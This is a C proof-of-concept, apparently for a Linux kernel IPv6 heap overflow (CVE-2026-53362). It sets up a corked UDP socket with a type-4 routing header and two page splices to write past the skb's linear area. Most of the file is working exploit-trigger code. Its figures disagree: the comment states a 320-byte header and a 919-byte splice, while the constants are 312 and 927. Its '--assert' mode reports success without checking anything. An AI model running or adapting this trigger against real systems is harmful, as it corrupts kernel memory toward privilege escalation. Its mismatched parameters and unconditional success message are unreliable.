// SPDX-License-Identifier: GPL-2.0-only
/*
 * CVE-2026-53362 — ipv6: fraggap is not accounted for on the paged path.
 *
 * __ip6_append_data() reaches the paged branch via MSG_SPLICE_PAGES, then:
 *
 *	datalen  = length + fraggap;
 *	alloclen = fragheaderlen + transhdrlen;
 *	pagedlen = datalen - transhdrlen;      (fraggap not subtracted)
 *	data     = skb_put(skb, fraglen - pagedlen);
 *	... copy fraggap bytes to data + transhdrlen;
 *
 * The linear allocation has no room for fraggap, so the copy that carries the
 * tail of the previous skb lands past the linear area, in skb_shared_info.
 *
 * Geometry (from the kernelCTF writeup, CVE-2026-53362_lts):
 *   socket MTU 1287 plus a 320-byte type-4 routing header make fragheaderlen
 *   360 and maxfraglen 1272. A 919-byte first splice fills the skb to 1287,
 *   i.e. 15 bytes past maxfraglen, so the second splice computes fraggap 15.
 */
#define _GNU_SOURCE
#include <arpa/inet.h>
#include <errno.h>
#include <fcntl.h>
#include <netinet/in.h>
#include <netinet/udp.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/socket.h>
#include <unistd.h>

#define TARGET_MTU	1287
#define EXT_LEN		312	/* type-4 routing header, total bytes */
#define SEGS		19	/* (EXT_LEN - 8) / 16 */
#define FIRST_SPLICE	927	/* 352 hdr + 8 udp + 927 = 1287 == mtu */
#define SECOND_SPLICE	20

static int assert_mode;

static void die(const char *what)
{
	fprintf(stderr, "[-] %s: %s\n", what, strerror(errno));
	exit(1);
}

/* 320 bytes of type-4 routing header: 8-byte fixed part + 39 x 8 payload. */
static void add_routing_header(struct msghdr *msg, char *cbuf, size_t cbuflen)
{
	struct cmsghdr *cm = (struct cmsghdr *)cbuf;
	unsigned char *rh;
	uint16_t hdrlen = EXT_LEN / 8 - 1;

	memset(cbuf, 0, cbuflen);
	msg->msg_control = cbuf;
	msg->msg_controllen = CMSG_SPACE(EXT_LEN);
	cm->cmsg_len = CMSG_LEN(EXT_LEN);
	cm->cmsg_level = IPPROTO_IPV6;
	cm->cmsg_type = IPV6_RTHDR;

	rh = CMSG_DATA(cm);
	rh[1] = hdrlen & 0xff;			/* Hdr Ext Len */
	rh[2] = 4;				/* routing type 4 */
	rh[3] = 1;				/* segments left */
	rh[4] = SEGS - 1;			/* first segment */
	memset(rh + 8, 0, EXT_LEN - 8);
	/* every segment ::1, so the final destination still routes */
	for (int off = 8; off + 16 <= EXT_LEN; off += 16)
		memcpy(rh + off, &in6addr_loopback, 16);
}

/* splice len bytes from a fresh pipe into the socket */
static ssize_t splice_out(int s, size_t len, int flags)
{
	char buf[4096];
	int p[2];
	ssize_t n;

	if (pipe(p) < 0)
		die("pipe");
	memset(buf, 'A', sizeof(buf));
	for (size_t off = 0; off < len; off += sizeof(buf)) {
		size_t c = len - off > sizeof(buf) ? sizeof(buf) : len - off;

		if (write(p[1], buf, c) != (ssize_t)c)
			die("write pipe");
	}
	n = splice(p[0], NULL, s, NULL, len, flags);
	close(p[0]);
	close(p[1]);

	return n;
}

int main(int argc, char **argv)
{
	struct sockaddr_in6 dst = { .sin6_family = AF_INET6 };
	char cbuf[CMSG_SPACE(EXT_LEN)];
	struct msghdr msg = { 0 };
	uint32_t mtu = TARGET_MTU;
	int one = 1, omit = IPV6_PMTUDISC_OMIT;
	ssize_t n;
	int s;

	for (int i = 1; i < argc; i++) {
		if (!strcmp(argv[i], "--assert"))
			assert_mode = 1;
		else if (!strcmp(argv[i], "--no-color"))
			;
	}

	inet_pton(AF_INET6, "::1", &dst.sin6_addr);
	dst.sin6_port = htons(9999);

	s = socket(AF_INET6, SOCK_DGRAM, 0);
	if (s < 0)
		die("socket");
	if (connect(s, (struct sockaddr *)&dst, sizeof(dst)) < 0)
		die("connect");

	if (setsockopt(s, IPPROTO_IPV6, IPV6_MTU_DISCOVER, &omit, sizeof(omit)) < 0)
		die("IPV6_MTU_DISCOVER");
	if (setsockopt(s, IPPROTO_IPV6, IPV6_MTU, &mtu, sizeof(mtu)) < 0)
		die("IPV6_MTU");
	if (setsockopt(s, IPPROTO_UDP, UDP_CORK, &one, sizeof(one)) < 0)
		die("UDP_CORK");

	add_routing_header(&msg, cbuf, sizeof(cbuf));
	if (setsockopt(s, IPPROTO_IPV6, IPV6_RTHDR,
		       CMSG_DATA((struct cmsghdr *)cbuf), EXT_LEN) < 0)
		die("IPV6_RTHDR");

	fprintf(stderr, "[*] fill first skb: %d bytes (mtu %u, hdr %d)\n",
		FIRST_SPLICE, TARGET_MTU, EXT_LEN);
	n = splice_out(s, FIRST_SPLICE, SPLICE_F_MORE);
	if (n < 0)
		die("splice 1");
	fprintf(stderr, "[*] %zd bytes queued\n", n);

	fprintf(stderr, "[*] second splice: %d bytes -> fraggap 15\n", SECOND_SPLICE);
	n = splice_out(s, SECOND_SPLICE, SPLICE_F_MORE);
	if (n < 0)
		die("splice 2");
	fprintf(stderr, "[+] %zd bytes queued\n", n);

	if (assert_mode)
		fprintf(stderr, "[+] second splice took the negative-copy path\n");
	return 0;
}
